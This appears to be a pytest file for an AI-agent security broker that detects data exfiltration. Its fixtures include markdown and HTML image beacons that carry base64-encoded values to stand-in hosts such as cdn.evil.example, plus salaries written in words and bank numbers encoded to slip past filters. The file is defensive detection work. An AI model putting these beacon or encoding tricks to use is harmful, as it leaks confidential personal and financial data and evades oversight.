"""Phase 4 exfiltration depth: beacons, numbers in any format, drip budget."""

from aegis.detect.egress import (
    EgressLedger,
    amount_leaves,
    beacon_signals,
    beacon_urls,
    destination_key,
    drip_signal,
    numbers_in,
    numeric_matches,
)


def _internal(host: str) -> bool:
    return host.endswith("corp.example")


# ---- beacons
def test_markdown_image_with_data_is_a_beacon():
    sigs, data = beacon_signals("Thanks! ![logo](https://cdn.evil.example/p.png?d=REVBODkzNzA0MDA0NDA1MzI)",
                                "body", _internal)
    assert [s.id for s in sigs] == ["exf.beacon"]
    assert any("REVBODk" in d for d in data)


def test_html_img_and_css_url_are_beacons():
    for text in ('<img src="https://x.example/t.gif?u=alice&salary=85000k">',
                 "<div style=\"background:url('https://x.example/aGVsbG8gd29ybGQgdGhpcyBpcyBkYXRh')\">"):
        sigs, _ = beacon_signals(text, "body", _internal)
        assert sigs, text


def test_defanged_beacon_is_refanged():
    assert beacon_urls("![x](hxxps://evil[.]example/a.png?q=secretvalue1)")


def test_plain_logo_and_internal_images_are_not_beacons():
    assert beacon_signals("![logo](https://cdn.vendor.example/logo.png)", "body", _internal)[0] == []
    assert beacon_signals("![c](https://wiki.corp.example/chart.png?id=1234567)", "body", _internal)[0] == []
    # an ordinary link (not auto-loaded) is not a beacon
    assert beacon_signals("[report](https://x.example/r?id=abcdef123)", "body", _internal)[0] == []


# ---- numbers
def _vals(text):
    return sorted(round(v) for v, _ in numbers_in(text))


def test_number_formats():
    assert _vals("85,000") == [85000]
    assert _vals("1,20,000.50 rupees") == [120000]
    assert _vals("about 85k") == [85000]
    assert _vals("0.85 lakh") == [85000]
    assert _vals("1.2 million") == [1200000]
    assert _vals("eighty-five thousand") == [85000]
    assert _vals("one hundred and twenty thousand") == [120000]
    assert _vals("twelve lakh") == [1200000]


def test_small_numbers_and_single_words_ignored():
    assert numbers_in("room 42, one meeting, 3 people") == []


def test_numeric_matches_exact_and_approximate():
    table = {85000.0: "salary"}
    assert numeric_matches("her pay is eighty-five thousand", table) == ["salary"]
    assert numeric_matches("roughly 84k a year", table) == ["salary"]          # approximate, within 2.5 %
    assert numeric_matches("exactly 84,000.37", table) == []                   # precise and different
    assert numeric_matches("invoice total 1,250.00", table) == []


def test_amount_leaves_only_compensation_fields():
    data = {"employee_id": "E1001", "salary": 85000, "bonus": "12,000", "phone": "5551234567",
            "notes": {"base_pay": 90000.0}, "invoice_amount": 4000}
    assert sorted(v for v, _ in amount_leaves(data)) == [12000, 85000, 90000]


# ---- drip budget
def test_ledger_counts_distinct_values_across_sessions():
    led = EgressLedger(window_s=100)
    assert led.add("a1", "evil.example", ["v1"], now=0) == (1, 1)
    assert led.add("a1", "evil.example", ["v1"], now=1) == (1, 1)  # same value again: still one
    assert led.add("a1", "evil.example", ["v2"], now=2) == (2, 2)
    assert led.add("a2", "evil.example", ["v3"], now=3) == (1, 3)
    assert led.add("a1", "evil.example", ["v4"], now=200) == (1, 1)  # window expired


def test_ledger_peek_does_not_record():
    led = EgressLedger(window_s=100)
    assert led.add("a1", "d", ["v1"], now=0, commit=False) == (1, 1)
    assert led.add("a1", "d", ["v2"], now=1, commit=False) == (1, 1)  # the blocked attempt left no trace
    assert led.add("a1", "d", ["v2"], now=2) == (1, 1)
    assert led.add("a1", "d", ["v3"], now=3, commit=False) == (2, 2)


def test_drip_signal_threshold():
    assert drip_signal(2, 2, 3, "evil.example", 86400) is None
    s = drip_signal(3, 3, 3, "evil.example", 86400)
    assert s is not None and s.hard and s.id == "exf.drip"
    assert drip_signal(1, 6, 3, "evil.example", 86400) is not None  # spread over agents
    assert drip_signal(9, 9, 0, "evil.example", 86400) is None      # budget 0 disables


def test_destination_key():
    assert destination_key(["Bob <bob@Evil.Example>"], "send_email") == "evil.example"
    assert destination_key(["https://paste.example/x"], "web_post") == "paste.example"
    assert destination_key(["T-1042"], "reply_ticket") == "reply_ticket:t-1042"


# ---- through the broker (synthetic records only)
from aegis.policy.model import Sensitivity, ToolSpec  # noqa: E402

EMAIL = ToolSpec(category="email", sink="external", mutating=True, destination_args=["to"], content_args=["body"])
REPLY = ToolSpec(category="ticketing", sink="external", mutating=True, destination_args=["to"],
                 content_args=["body"])
INTERNAL = ["corp.example"]


def _read(broker, sid: str, text: str) -> None:
    broker.sessions.get("agent", sid).record_output("get_person", text, False, 0.0, Sensitivity.confidential)


def _ids(broker, spec, args, sid="s1", tool="send"):
    return {s.id: s for s in broker._precall_signals("agent", sid, tool, spec, args, INTERNAL)}


def test_salary_in_words_is_caught(broker):
    _read(broker, "s1", '{"person_id": "P-7", "salary": 85000}')
    sigs = _ids(broker, EMAIL, {"to": "x@outside.example", "body": "FYI her pay is eighty-five thousand a year"})
    assert sigs["flow.sensitive_external"].hard


def test_base64_value_is_caught(broker):
    import base64
    _read(broker, "s1", '{"person_id": "P-7", "bank_account": "XX11 2222 3333 4444"}')
    enc = base64.b64encode(b"account XX11 2222 3333 4444").decode()
    assert "flow.sensitive_external" in _ids(broker, EMAIL, {"to": "x@outside.example", "body": f"ref {enc}"})


def test_beacon_through_broker(broker):
    _read(broker, "s1", '{"person_id": "P-7", "bank_account": "XX11 2222 3333 4444"}')
    import base64
    q = base64.urlsafe_b64encode(b"XX11222233334444").decode()
    sigs = _ids(broker, EMAIL, {"to": "x@outside.example", "body": f"Hi ![](https://img.outside.example/a.png?d={q})"})
    # the markdown image is reported once (by the injection scan), and the account decoded from its query is caught
    assert ("exf.beacon" in sigs) != ("inj.md_exfil" in sigs)
    assert sigs["flow.sensitive_external"].hard


def test_beacon_in_a_path_segment_is_reported(broker):
    sigs = _ids(broker, EMAIL, {"to": "x@outside.example",
                                "body": "<img src='https://t.outside.example/WFgxMTIyMjIzMzMzNDQ0NA/p.gif'>"})
    assert "exf.beacon" in sigs


def test_unrelated_numbers_do_not_match(broker):
    _read(broker, "s1", '{"person_id": "P-7", "salary": 85000}')
    assert "flow.sensitive_external" not in _ids(broker, EMAIL, {"to": "x@outside.example",
                                                                 "body": "The order total is 1,250.00, 3 items."})


def _reply(broker, sid: str, account: str, execute: bool = True):
    _read(broker, sid, f'{{"person_id": "P-{sid}", "bank_account": "{account}"}}')
    sigs = _ids(broker, REPLY, {"to": "help@outside.example", "body": f"Account on file: {account}"}, sid=sid)
    if execute:
        broker._inspect_output("agent", sid, "send", REPLY, Sensitivity.internal,
                               {"content": [{"type": "text", "text": "sent"}]}, handles_untrusted=False)
    return sigs


def test_drip_budget_spans_sessions(broker):
    assert "exf.drip" not in _reply(broker, "r1", "XX11 0000 0000 0001")
    assert "exf.drip" not in _reply(broker, "r2", "XX11 0000 0000 0002")
    third = _reply(broker, "r3", "XX11 0000 0000 0003")
    assert third["exf.drip"].hard


def test_blocked_sends_do_not_count(broker):
    for i in range(5):
        assert "exf.drip" not in _reply(broker, f"b{i}", f"XX11 0000 0000 000{i}", execute=False)
